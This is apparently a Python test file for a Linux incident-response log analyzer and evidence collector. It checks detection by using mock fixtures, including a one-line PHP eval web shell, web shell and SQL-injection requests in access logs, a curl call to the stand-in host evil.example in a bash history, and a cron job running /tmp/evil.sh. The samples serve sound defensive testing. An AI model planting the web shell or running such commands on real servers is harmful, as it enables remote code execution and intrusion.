# -*- coding: utf-8 -*-
"""Linux 版离线分析器 + 采集脚本（Git Bash 语法/函数级）测试。
运行: python tests/test_linux.py
输出: TEST_LINUX OK
"""
import os
import shutil
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
PY = sys.executable
ANALYZER = os.path.join(ROOT, "ir_analyze_linux.py")
COLLECT = os.path.join(ROOT, "ir_collect_linux.sh")
BASH_CANDIDATES = [
    r"D:\Base\apps\git\current\usr\bin\bash.exe",
    r"C:\Program Files\Git\usr\bin\bash.exe",
    "bash",
]


def write_f(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(text)


def test_analyzer():
    d = tempfile.mkdtemp(prefix="ir_linux_mock_")
    try:
        write_f(os.path.join(d, "logs", "var", "log", "auth.log"), "\n".join([
            "Dec 24 09:00:01 srv sshd[100]: Accepted password for root from 203.0.113.9 port 50000 ssh2",
            "Dec 24 09:01:01 srv sshd[101]: Failed password for invalid user admin from 198.51.100.7 port 50001 ssh2",
            "Dec 24 09:02:01 srv sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/cat /etc/shadow",
            "Dec 24 09:03:01 srv sshd[102]: Accepted publickey for deploy from 192.0.2.5 port 50002 ssh2",
            "Dec 23 09:04:01 srv sshd[103]: Failed password for root from 192.0.2.99 port 50003 ssh2",
            " continuation line for stack trace",
        ]) + "\n")
        write_f(os.path.join(d, "logs", "var", "log", "nginx", "access.log"), "\n".join([
            '203.0.113.9 - - [24/Dec/2026:09:10:00 +0800] "GET /index.php?id=1%20union%20select%201,2 HTTP/1.1" 200 512 "-" "curl/7.68"',
            '192.0.2.5 - - [24/Dec/2026:09:11:00 +0800] "GET /logo.png HTTP/1.1" 200 1024 "-" "Mozilla/5.0"',
            '192.0.2.6 - - [24/Dec/2026:09:12:00 +0800] "GET /../../etc/passwd HTTP/1.1" 403 200 "-" "curl/7.68"',
            '192.0.2.5 - - [24/Dec/2026:09:13:00 +0800] "GET /boom HTTP/1.1" 502 0 "-" "Mozilla/5.0"',
            '192.0.2.5 - - [23/Dec/2026:09:14:00 +0800] "GET /old HTTP/1.1" 200 10 "-" "x"',
        ]) + "\n")
        write_f(os.path.join(d, "logs", "var", "log", "nginx", "error.log"), "\n".join([
            "2026/12/24 09:15:00 [error] 1234#0: *5 open() \"/var/www/x\" failed (2: No such file or directory), client: 203.0.113.9, server: _, request: \"GET /x HTTP/1.1\"",
            "2026/12/23 09:16:00 [crit] 1234#0: old error, client: 192.0.2.9",
        ]) + "\n")
        write_f(os.path.join(d, "logs", "journal", "journal.log"), "\n".join([
            "2026-12-24T09:20:00+0800 srv sshd[1]: error: kex_exchange_identification: Connection closed by remote host evil.example",
            "2026-12-24T09:21:00+0800 srv cron[2]: info: normal message",
        ]) + "\n")
        write_f(os.path.join(d, "logs", "www", "wwwlogs", "www.example.com.log"), "\n".join([
            '203.0.113.9 - - [24/Dec/2026:09:30:00 +0800] "GET /uploads/x.php?cmd=id HTTP/1.1" 200 10 "-" "curl/7.68"',
            '192.0.2.5 - - [24/Dec/2026:09:31:00 +0800] "GET / HTTP/1.1" 200 100 "-" "Mozilla/5.0"',
        ]) + "\n")
        write_f(os.path.join(d, "config", "etc", "passwd"), "root:x:0:0:root:/root:/bin/bash\n")
        write_f(os.path.join(d, "meta", "ioc.txt"), "203.0.113.9\nevil.example\n")
        write_f(os.path.join(d, "meta", "web_paths.txt"), "# web\nROOT /www/wwwroot/site\nLOGPATH /www/wwwlogs/site_custom.log\nCOPIED_LOG /www/wwwlogs/site_custom.log\nLOG_MISSING /www/wwwlogs/none.log\n")
        write_f(os.path.join(d, "webroot_recent.csv"), "Server,WebRoot,RelPath,Extension,Size,Mtime,Sha256,Flag\n-,/www/wwwroot/site,shell.php,php,32,2026-12-24 10:00:00,-,RECENT;SUSPICIOUS_NAME;WEBSHELL_HINT\n")

        arch_dir = os.path.join(d, "tmp_arch")
        r = subprocess.run([PY, ANALYZER, d, "--start", "2026-12-24 00:00", "--end", "2026-12-24 23:59",
                            "--archive-dir", arch_dir],
                           capture_output=True, text=True, encoding="utf-8", errors="replace")
        assert r.returncode == 0, r.stdout + r.stderr
        assert "archive=" in r.stdout, "no archive line: " + r.stdout
        import tarfile
        archs = [x for x in os.listdir(arch_dir) if x.startswith("ir_analysis_") and x.endswith(".tar.gz")]
        assert archs, "analysis archive missing"
        with tarfile.open(os.path.join(arch_dir, archs[0]), "r:gz") as tf:
            names = tf.getnames()
        assert "analysis.md" in names and "timeline.csv" in names and "ioc_hits.csv" in names, names
        out = os.path.join(d, "analysis")
        md = open(os.path.join(out, "analysis.md"), encoding="utf-8").read()
        tl = open(os.path.join(out, "timeline.csv"), encoding="utf-8-sig").read()
        hits = open(os.path.join(out, "ioc_hits.csv"), encoding="utf-8-sig").read()
        for needle in ("Linux 应急响应分析报告", "SSH 登录", "IOC 命中", "可疑请求 URI", "audit"):
            assert needle in md, "missing in md: " + needle
        assert "203.0.113.9" in hits and "evil.example" in hits, "ioc hits missing"
        assert "auth_ok" in tl and "auth_fail" in tl and "web_suspicious" in tl and "web_error" in tl, "timeline kinds missing"
        assert "wwwlogs" in tl and "cmd=id" in tl, "baota/wwwlogs access log not analyzed"
        assert "192.0.2.99" not in tl, "outside-window auth event leaked"
        assert "/old" not in tl, "outside-window web event leaked"
        assert "continuation line" not in tl
        assert "web:" in r.stdout, "no web line: " + r.stdout
        assert "Web 根目录与近期文件（M14）" in md and "shell.php" in md, "web section missing"
        print("analyzer mock OK")
        return d
    except Exception:
        shutil.rmtree(d, ignore_errors=True)
        raise


def find_bash():
    for b in BASH_CANDIDATES:
        try:
            r = subprocess.run([b, "--version"], capture_output=True, text=True, timeout=10)
            if r.returncode == 0:
                return b
        except Exception:
            continue
    return None


def to_msys_path(p):
    p = p.replace("\\", "/")
    if len(p) > 1 and p[1] == ":":
        return "/" + p[0].lower() + p[2:]
    return p


def test_collector_bash():
    bash = find_bash()
    if not bash:
        print("bash not found, skip collector bash test")
        return
    # 1) 语法检查（行尾转 LF 后检查，防止 Windows 编辑器带入 CRLF）
    src = open(COLLECT, "rb").read()
    assert b"\r\n" not in src, "ir_collect_linux.sh must use LF line endings"
    r = subprocess.run([bash, "-n", COLLECT], capture_output=True, text=True, timeout=30)
    assert r.returncode == 0, "bash -n failed: " + r.stderr
    print("bash -n OK")

    # 2) 伪造根目录做函数级/端到端测试
    d = tempfile.mkdtemp(prefix="ir_linux_root_")
    try:
        write_f(os.path.join(d, "var", "log", "auth.log"), "\n".join([
            "Dec 24 09:00:01 srv sshd[1]: Accepted password for root from 203.0.113.9 port 1 ssh2",
            " continuation line",
            "Dec 23 09:00:01 srv sshd[2]: Failed password for root from 198.51.100.7 port 1 ssh2",
        ]) + "\n")
        write_f(os.path.join(d, "etc", "passwd"), "root:x:0:0:root:/root:/bin/bash\n")
        write_f(os.path.join(d, "etc", "crontab"), "*/5 * * * * root /tmp/evil.sh\n")
        write_f(os.path.join(d, "root", ".bash_history"), "whoami\ncurl http://evil.example/a\n")
        write_f(os.path.join(d, "www", "wwwlogs", "site.log"), "\n".join([
            '203.0.113.9 - - [24/Dec/2026:09:30:00 +0800] "GET /x HTTP/1.1" 200 10 "-" "curl/7.68"',
        ]) + "\n")
        write_f(os.path.join(d, "www", "server", "nginx", "conf", "nginx.conf"), "server { listen 80; }\n")
        write_f(os.path.join(d, "tmp", "evil.sh"), "#!/bin/sh\nid\n")
        write_f(os.path.join(d, "etc", "nginx", "conf.d", "site.conf"),
                "server {\n    listen 80;\n    root /www/wwwroot/site;\n    access_log /www/wwwlogs/site_custom.log;\n    error_log /www/wwwlogs/site_err.log;\n}\n")
        write_f(os.path.join(d, "www", "wwwlogs", "site_custom.log"),
                '203.0.113.9 - - [24/Dec/2026:10:00:00 +0800] "GET /shell.php?cmd=id HTTP/1.1" 200 10 "-" "curl/7.68"\n')
        write_f(os.path.join(d, "www", "wwwroot", "site", "shell.php"), "<?php eval($_POST['x']); ?>\n")
        write_f(os.path.join(d, "www", "wwwroot", "site", "img", "logo.php.jpg"), "GIF89a\n")
        mt = time.mktime(time.strptime("2026-12-24 10:00:00", "%Y-%m-%d %H:%M:%S"))
        for fp in (os.path.join(d, "www", "wwwroot", "site", "shell.php"),
                   os.path.join(d, "www", "wwwroot", "site", "img", "logo.php.jpg")):
            os.utime(fp, (mt, mt))

        msys_root = to_msys_path(d)
        msys_out = to_msys_path(os.path.join(d, "out"))
        msys_arch = to_msys_path(os.path.join(d, "arch"))
        script = r'''
set -e
export IR_ROOT="$1"
export IR_NO_MAIN=0
cd "$2/.."
bash "$3" -o "$4" -s "2026-12-24 00:00" -e "2026-12-24 23:59" -n
'''
        # 通过 bash -c 执行，参数传路径
        cmd = [bash, "-c", 'export IR_ROOT="$1"; export IR_TMP_DIR="$4"; export PATH="/usr/bin:/bin:/mingw64/bin:$PATH"; bash "$2" -o "$3" -s "2026-12-24 00:00" -e "2026-12-24 23:59" -n',
               "_", msys_root, to_msys_path(COLLECT), msys_out, msys_arch]
        env = dict(os.environ)
        r = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=180, env=env)
        assert r.returncode == 0, "collector run failed: " + (r.stdout + r.stderr)[-2000:]
        assert "IR Collect Linux done ->" in r.stdout, r.stdout[-1000:]
        out_dir = os.path.join(d, "out")
        for fn in ("summary.md", "errors.txt", "manifest.sha256", "run_info.txt"):
            assert os.path.exists(os.path.join(out_dir, fn)), "missing " + fn
        assert os.path.exists(os.path.join(out_dir, "logs", "var", "log", "auth.log")), "auth.log not collected"
        auth = open(os.path.join(out_dir, "logs", "var", "log", "auth.log"), encoding="utf-8", errors="replace").read()
        assert "Accepted password" in auth and "continuation line" in auth, "window filter dropped in-window lines"
        assert "Dec 23" not in auth, "window filter kept out-of-window line"
        assert os.path.exists(os.path.join(out_dir, "config", "etc", "passwd")), "config not copied"
        assert os.path.exists(os.path.join(out_dir, "history", "root", ".bash_history")), "history not copied"
        cron_txt = open(os.path.join(out_dir, "persistence", "cron.txt"), encoding="utf-8", errors="replace").read()
        assert "evil.sh" in cron_txt, "cron not collected"
        assert os.path.exists(os.path.join(out_dir, "logs", "www", "wwwlogs", "site.log")), "wwwlogs not collected"
        assert os.path.exists(os.path.join(out_dir, "config", "www", "server", "nginx", "conf", "nginx.conf")), "baota nginx conf not copied"
        tmp_txt = open(os.path.join(out_dir, "meta", "tmp_suspicious.txt"), encoding="utf-8", errors="replace").read()
        assert "evil.sh" in tmp_txt, "tmp suspicious listing missing"
        assert os.path.exists(os.path.join(out_dir, "meta", "packages.txt")), "packages list missing"
        assert os.path.exists(os.path.join(out_dir, "meta", "web_recent.txt")), "web_recent missing"
        wp = open(os.path.join(out_dir, "meta", "web_paths.txt"), encoding="utf-8", errors="replace").read()
        assert "ROOT /www/wwwroot/site" in wp, "web root not discovered: " + wp[:300]
        assert "LOGPATH /www/wwwlogs/site_custom.log" in wp, "custom log path not discovered"
        assert "COPIED_LOG /www/wwwlogs/site_custom.log" in wp, "custom log not recorded"
        assert os.path.exists(os.path.join(out_dir, "logs", "www", "wwwlogs", "site_custom.log")), "custom log not collected"
        wcsv = open(os.path.join(out_dir, "webroot_recent.csv"), encoding="utf-8", errors="replace").read()
        assert "WEBSHELL_HINT" in wcsv and "SUSPICIOUS_NAME" in wcsv, "webshell flags missing: " + wcsv[:600]
        assert "logo.php.jpg" in wcsv and "DOUBLE_EXT" in wcsv, "double ext flag missing"
        arch_path = os.path.join(d, "arch", "out.tar.gz")
        assert os.path.exists(arch_path), "collector archive missing"
        import tarfile
        with tarfile.open(arch_path, "r:gz") as tf:
            names = tf.getnames()
        assert any(x.endswith("summary.md") for x in names) and any(x.endswith("logs/var/log/auth.log") for x in names), names[:10]
        print("bash collector mock OK")
    finally:
        shutil.rmtree(d, ignore_errors=True)


def main():
    test_analyzer()
    test_collector_bash()
    print("TEST_LINUX OK")


if __name__ == "__main__":
    main()
